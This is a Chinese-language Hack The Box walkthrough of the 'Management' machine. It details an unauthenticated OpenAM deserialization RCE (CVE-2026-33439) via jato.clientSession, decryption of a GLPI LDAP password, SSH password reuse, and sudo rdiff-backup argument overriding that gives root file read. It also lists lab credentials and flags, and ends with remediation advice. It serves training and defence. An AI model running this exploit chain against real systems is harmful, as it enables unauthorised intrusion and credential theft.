---
title: HTB-Management（OpenAM 反序列化 RCE → GLPI 配置解密 → rdiff-backup sudo 提权）
description: Hack The Box | Linux | Medium | CVE-2026-33439
---
<!--more-->

## 题目考点

- **CVE-2026-33439**：OpenAM `jato.clientSession` 未授权 Java 反序列化 RCE（绕过 CVE-2021-35464 时代给 `jato.pageSession` 打的 `WhitelistObjectInputStream` 补丁）
- 前端 JS 被 AES-GCM 加密，但**解密密钥硬编码在 HTML 里**（顺带考一手"前端加密≠安全"）
- GLPI 的 `GLPIKey`（libsodium XChaCha20-Poly1305）解密 LDAP 绑定口令 → **密码复用**拿下一跳
- **sudoers 通配符 `*` + rdiff-backup 参数覆盖**：把受限的 root 备份服务端变成"以 root 读任意文件"的原语
- 附带技巧：只有命令执行、没有 TTY 时，用 `SSH_ASKPASS` + `setsid` 验证本地账号口令

--------

## 一、信息收集

### 1.1 端口与服务

```
22/tcp  open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux)
80/tcp  open  http    nginx 1.24.0 → 301 https://management.htb/
443/tcp open  ssl/http nginx 1.24.0
      ssl-cert: Subject: commonName=management.htb/organizationName=Management Managed Services Ltd
      Subject Alternative Name: DNS:management.htb, DNS:*.management.htb   ← 有通配证书，暗示存在子域
```

写入 hosts（证书泛域名提示后面要做 vhost 枚举）：

```bash
echo "10.129.244.176 management.htb" | sudo tee -a /etc/hosts
```

### 1.2 主站：一个"自加密"的 SPA

`https://management.htb/` 返回 2360 字节的壳页面，`<div id="app">` 里只有 "Loading Management…"，真正的逻辑靠内联脚本解密后 `eval`：

```js
var KEY="C+XDTUB0EuPY7BE+xzRcMP6dNjWd0h0GPxdt8tWSTVY=",FILE="assets/app.enc";
// raw = atob(文件内容) ; iv = raw[0:12] ; ct = raw[12:]
// AES-GCM(key=atob(KEY), iv) 解密 → (0,eval)(明文)
```

**密钥就明文写在 HTML 里**，所以加密形同虚设。把 `assets/app.enc` 拉下来自己解密：

```java
byte[] key = Base64.getDecoder().decode("C+XDTUB0EuPY7BE+xzRcMP6dNjWd0h0GPxdt8tWSTVY=");
byte[] raw = Base64.getDecoder().decode(new String(Files.readAllBytes(Paths.get("app.enc"))).trim());
byte[] iv = Arrays.copyOfRange(raw, 0, 12);
byte[] ct = Arrays.copyOfRange(raw, 12, raw.length);   // Java 的 GCM 期望 ct||tag
Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, iv));
Files.write(Paths.get("app.js"), c.doFinal(ct));
```

解出来是 javascript-obfuscator 混淆过的 JS。**不解混淆也没关系**——直接用 headless 浏览器渲染页面更快：

```bash
msedge.exe --headless=new --disable-gpu --ignore-certificate-errors \
  --virtual-time-budget=10000 --dump-dom https://management.htb/
```

渲染结果里出现了关键链接：**`https://sso.management.htb/`**（Client login）。

### 1.3 子域枚举

用 `--resolve` 把候选子域都指到目标 IP，对比响应差异：

```bash
curl -s -k -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}\n" \
  --resolve "$h:443:10.129.244.176" "https://$h/"
```

结果非常干净——**只有 `sso.management.htb` 是真 vhost**（302 → `/openam/`），其余全部命中通配符跳回主站。

```
sso.management.htb   302|154|https://sso.management.htb/openam/
其他所有子域           301|178|https://management.htb/
```

顺带读一下 nginx 配置可以确认全貌（39 行，只有两个 server 块）：

```nginx
server { server_name management.htb;     root /var/www/management; }   # 静态 SPA
server { server_name sso.management.htb; location / { proxy_pass http://127.0.0.1:8080; } }  # OpenAM
```

### 1.4 身份服务：OpenAM

```
GET /openam/            → 200（ForgeRock/OpenIdentityPlatform）
GET /openam/UI/Login    → 302 /openam/XUI#login/
GET /openam/ccversion/Version → 200（Jato 页面）
```

版本号在 `/opt/openam/config/.version`（拿到 shell 后读的）：**OpenAM 16.0.5 Build a901278f65**，后端 Tomcat 10.1.52 / Java 21。

--------

## 二、CVE-2026-33439：未授权 RCE

### 2.1 漏洞原理

OpenAM 内置古老的 **Jato** 框架。CVE-2021-35464 就是 `jato.pageSession` 参数被直接反序列化；官方随后给该参数套了 `WhitelistObjectInputStream` 白名单。

**CVE-2026-33439 是同一个洞的绕过**：另一个参数 **`jato.clientSession`** 走的是**不带白名单**的 `ObjectInputStream`。影响 < 16.0.6，本机 16.0.5，正中靶心。

触发点：任意**含 `<jato:form>` 标签的 JATO ViewBean 页面**，例如密码重置页 `/openam/ui/PWResetUserValidation`（未认证可达，200）。

### 2.2 Payload 构造

公开 PoC（`infernosalex/CVE-2026-33439-Python-PoC`）把 gadget 以 **base85 + zlib** 形式内嵌，运行时：

```
raw = zlib.decompress(base64.b85decode(PACKED))     # Java 序列化字节流，魔数 \xac\xed\x00\x05
assert sha256(raw) == 48706d3ee12f3fde0f388577b1f21db9f587daecc23140bac6b9f22edee28d74
payload = base64.urlsafe_b64encode(raw).rstrip('=')  # URL-safe base64，去掉 padding
```

gadget 链是 **shaded Click + Xalan `TemplatesImpl`**（`PriorityQueue.readObject → ColumnComparator.compare → PropertyUtils → TemplatesImpl.getOutputProperties`），执行效果是**读取 HTTP 头 `cmd` 并把命令输出回显到响应体**——所以利用后等于一个"HTTP 命令执行接口"。

本机没有可用 Python，我用 PHP 复刻了解码（脚本里有 SHA256 校验位，能自证解对没解对）：

```
packed b85: 2874 chars -> b85-decoded 2299 bytes -> inflated 4701 bytes
sha256: 48706d3ee12f3fde0f388577b1f21db9f587daecc23140bac6b9f22edee28d74  ✔ 匹配
Java magic \xac\xed\x00\x05 ✔
base64: 6268 chars（rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1Z...  ← PriorityQueue）
```

### 2.3 触发

```bash
curl -s -k --resolve "sso.management.htb:443:10.129.244.176" \
  -H "cmd: id" \
  "https://sso.management.htb/openam/ui/PWResetUserValidation?jato.clientSession=<payload>"
```

```
uid=996(openam) gid=987(openam) groups=987(openam)
```

**未授权 RCE 到手**。多命令用 `;` 分隔即可（`cmd: id; hostname; uname -a`）。

--------

## 三、openam → owen

### 3.1 这台机器上有什么

```
/opt/openam            身份服务（OpenAM + OpenDJ）—— 我们的立足点
/opt/openam-tomcat     Tomcat，8080
/opt/glpi              GLPI 11.0.5 —— 服务台，但**没有在跑**（nginx 无 PHP location，只有磁盘）
/opt/backup            备份站资源（index.html/assets，与主站完全相同）
/opt/backups/system    root:root 700
/opt/sysmon            监控，root:root 700
/etc/sudoers.d/owen-backups   ← 提权线索
```

### 3.2 GLPI 的数据库口令

GLPI 虽然没运行，但配置是**世界可读**的：

```bash
cat /opt/glpi/config/config_db.php
```

```php
public $dbhost     = '127.0.0.1';
public $dbuser     = 'glpi';
public $dbpassword = '8rhu0L6Pw4Y7';
public $dbdefault  = 'glpidb';
```

连库看用户表——只有 GLPI 自带的演示账号（`glpi/post-only/tech/normal`），没有 owen：

```sql
select id,name,realname,firstname,password from glpi_users;
```

### 3.3 真正的宝藏：LDAP 绑定口令（GLPI 加密）

```sql
select * from glpi_authldaps\G
```

```
            name: Management Directory
            host: sso.management.htb
          basedn: dc=management,dc=htb
          rootdn: cn=svc-glpi,ou=services,dc=management,dc=htb
 rootdn_passwd: avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==
         comment: Primary directory bind used to synchronise managed client accounts.
```

GLPI 会把 `rootdn_passwd` 加密存储，加密密钥就在同目录下：`/opt/glpi/config/glpicrypt.key`（32 字节，世界可读）。

看 GLPI 自己的解密实现（`/opt/glpi/src/GLPIKey.php`）：

```php
$string = base64_decode($string);
$nonce  = mb_substr($string, 0, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES, '8bit'); // 24
$ciphertext = mb_substr($string, SODIUM_CRYPTO_AEAD_XCHACHA20POLY1305_IETF_NPUBBYTES, null, '8bit');
$plaintext = sodium_crypto_aead_xchacha20poly1305_ietf_decrypt($ciphertext, $nonce, $nonce, $key);
```

即 **XChaCha20-Poly1305，nonce 24 字节前缀，AD 与 nonce 相同，key = glpicrypt.key 原始 32 字节**。

目标机上正好装了 PHP 8.3（`/usr/bin/php`）且有 `sodium` 扩展，直接原地解密：

```bash
php -r '$key=file_get_contents("/opt/glpi/config/glpicrypt.key");
        $raw=base64_decode("avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==");
        $n=substr($raw,0,24); $c=substr($raw,24);
        echo sodium_crypto_aead_xchacha20poly1305_ietf_decrypt($c,$n,$n,$key);'
```

```
WpczC40GhTbk
```

> AEAD 认证能通过，说明解出来的明文是**真口令**（不是"解错了"的垃圾），这一点很重要——后面 LDAP 绑定失败时才能确定是账号/环境问题而不是解密问题。

（顺带记录：`svc-glpi` 这个 DN 并不存在于 LDAP 里，GLPI 配置还指向 389 端口而实际监听是 50389 —— 这套 LDAP 集成本身就是**遗留配置**。所以目标是口令本身，不是 LDAP。）

### 3.4 密码复用 → owen

拿到 `WpczC40GhTbk` 后，用**另一个服务**的口令去试本地账号。本机只有 root 和 `owen` 两个带 shell 的用户，而 `/home/owen` 是 750，直接看不到 user.txt。

难点是：我们只有命令执行，**没有 TTY**，`su`/`sudo` 都无法交互输入口令。用 `SSH_ASKPASS` 强制非交互取密码：

```bash
printf '#!/bin/sh\necho "WpczC40GhTbk"\n' > /tmp/apx.sh && chmod +x /tmp/apx.sh
SSH_ASKPASS=/tmp/apx.sh SSH_ASKPASS_REQUIRE=force setsid \
  ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
      owen@127.0.0.1 'id; cat /home/owen/user.txt'
```

```
uid=1000(owen) gid=1000(owen) groups=1000(owen)
f8d94647e95dc4b2822d08ac59456264
```

**口令复用成立**：GLPI 的 LDAP 绑定口令 = owen 的系统口令。

--------

## 四、owen → root

### 4.1 枚举 sudo

```bash
sudo -l
```

```
User owen may run the following commands on management:
    (root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

`rdiff-backup` 版本 2.2.6。而 `/opt/backup/rdiff-backup-data` 是 **root:root 700** 的备份仓库，`/opt/backups/system` 同样是 root 专属——**这个 sudo 规则的本意就是让 owen 通过 rdiff-backup 服务端去读备份**，而它同时给了我们一个提权原语。

### 4.2 三个关键细节（这里最容易卡住）

**① 末尾那个 `*` 是通配符，但它需要至少一个参数**

```bash
echo | sudo -n /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only
# → sudo: a password is required        （无额外参数，规则不匹配）

echo | sudo -n /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --terminal-verbosity 0
# → 以 root 执行成功（rdiff-backup 因空 stdin 报错退出）
```

更重要的是：既然 `*` 能匹配任意后续参数，我们就可以**追加同名选项来覆盖前面的限制**：

```
--restrict-path /opt/backup  ... --restrict-path /          # 把受限目录放宽到 /
--restrict-mode read-only    ... --restrict-mode read-write # 把只读模式改成可写
```

**② 必须先摸清限制确实生效**（否则会误以为规则形同虚设）

用 rdiff-backup 自己当客户端去驱动这个 root 服务端，一开始收到的是：

```
rdiff_backup.Security.Violation:
invalid request for function: fs_abilities.single_set_globals
Compared to b'/opt/backup' restricted read-only.
```

说明服务端确实在按 `--restrict-path /opt/backup --restrict-mode read-only` 拦截。**这一步是分水岭**：只有确认了拦截存在，追加参数覆盖才有意义。

**③ `--remote-schema` 必须包含 `{h}` 占位符，且替换结果必须是合法参数**

rdiff-backup 要求远程 schema 里有占位符，否则直接 `Fatal Error: Invalid remote schema`。而占位符又必须落在 sudoers 的 `*` 区间内（不能动前面固定的那串参数）。解法是把占位符当作**某个选项的值**，再把「host 名」取成合法的值：

```bash
# {h} 会被替换成 host 字符串；这里 host 取 "0"
S='sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only \
    --restrict-path / --restrict-mode read-write --terminal-verbosity {h}'
```

### 4.3 以 root 身份读任意文件

把远程的 `/root` 整个"镜像"到本地（服务端以 root 读取，客户端以 owen 落盘）：

```bash
S='sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / --restrict-mode read-write --terminal-verbosity {h}'
rdiff-backup --remote-schema "$S" '0::/root' /tmp/rootcopy

ls -la /tmp/rootcopy
cat /tmp/rootcopy/root.txt
```

```
-rw-r----- 1 owen owen 33 root.txt
12ece5a6a10e826b5c815f1635eaaa3f
```

**root flag 到手。** 顺带 `/tmp/rootcopy/.ssh/` 里还有 **root 的 SSH 私钥 `id_ed25519`**（可直接 `ssh -i` 登录，无需再改任何配置）。

--------

## 五、完整链路

```
nmap → 80/443 (nginx) → management.htb
  └─ 主站 SPA 的 JS 用 AES-GCM 加密，但 KEY 硬编码在 HTML 里
      └─ 解密/headless 渲染 → 发现 sso.management.htb
          └─ OpenAM 16.0.5（< 16.0.6）
              └─ CVE-2026-33439：jato.clientSession 反序列化（绕过 pageSession 白名单）
                  └─ GET /openam/ui/PWResetUserValidation + cmd: 头  ⇒ shell as openam
                      └─ /opt/glpi/config/config_db.php 泄露 DB 口令
                          └─ glpi_authldaps.rootdn_passwd + glpicrypt.key
                              └─ GLPIKey(XChaCha20-Poly1305) 解密 ⇒ WpczC40GhTbk
                                  └─ 口令复用 ⇒ ssh owen ⇒ user.txt
                                      └─ sudo NOPASSWD rdiff-backup --server ... *
                                          └─ 追加 --restrict-path / --restrict-mode read-write
                                              └─ 以 root 镜像 /root ⇒ root.txt
```

--------

## 六、修复建议

1. **升级 OpenAM 到 ≥ 16.0.6**（CVE-2026-33439）；同时清理 `/openam/ccversion/*`、`/openam/ui/PWReset*` 等 legacy Jato 端点
2. **前端加密要配密钥管理**：把解密密钥硬编码在同一页面 = 只做了混淆，不是保护
3. **禁止跨系统口令复用**；GLPI 的 LDAP 绑定口令应当是专用、独立的服务账号
4. **收紧 sudoers**：去掉末尾的 `*`，或改用精确参数；`rdiff-backup --server` 即使带 `--restrict-path`，只要允许覆盖参数就等价于给 root
5. 严格设置文件权限，别让业务用户读到其它服务的配置文件（本例 `config_db.php` / `glpicrypt.key` 都是 644）

--------

## FLAG

```plain
user.txt: f8d94647e95dc4b2822d08ac59456264
root.txt: 12ece5a6a10e826b5c815f1635eaaa3f
```

--------

## 参考

- OpenIdentityPlatform OpenAM 安全公告 GHSA-2cqq-rpvq-g5qj（CVE-2026-33439） — https://github.com/OpenIdentityPlatform/OpenAM/security/advisories/GHSA-2cqq-rpvq-g5qj
- CVE-2026-33439 详情 — https://nvd.nist.gov/vuln/detail/CVE-2026-33439
- Python PoC（payload 与利用脚本） — https://github.com/infernosalex/CVE-2026-33439-Python-PoC
- CVE-2021-35464（同源历史漏洞，PortSwigger 分析） — https://portswigger.net/research/pre-auth-rce-in-forgerock-openam-cve-2021-35464
- GLPI `GLPIKey`（XChaCha20-Poly1305 字段加密） — https://github.com/glpi-project/glpi/blob/main/src/GLPIKey.php
- rdiff-backup 手册 — https://rdiff-backup.net/docs/rdiff-backup.1.html
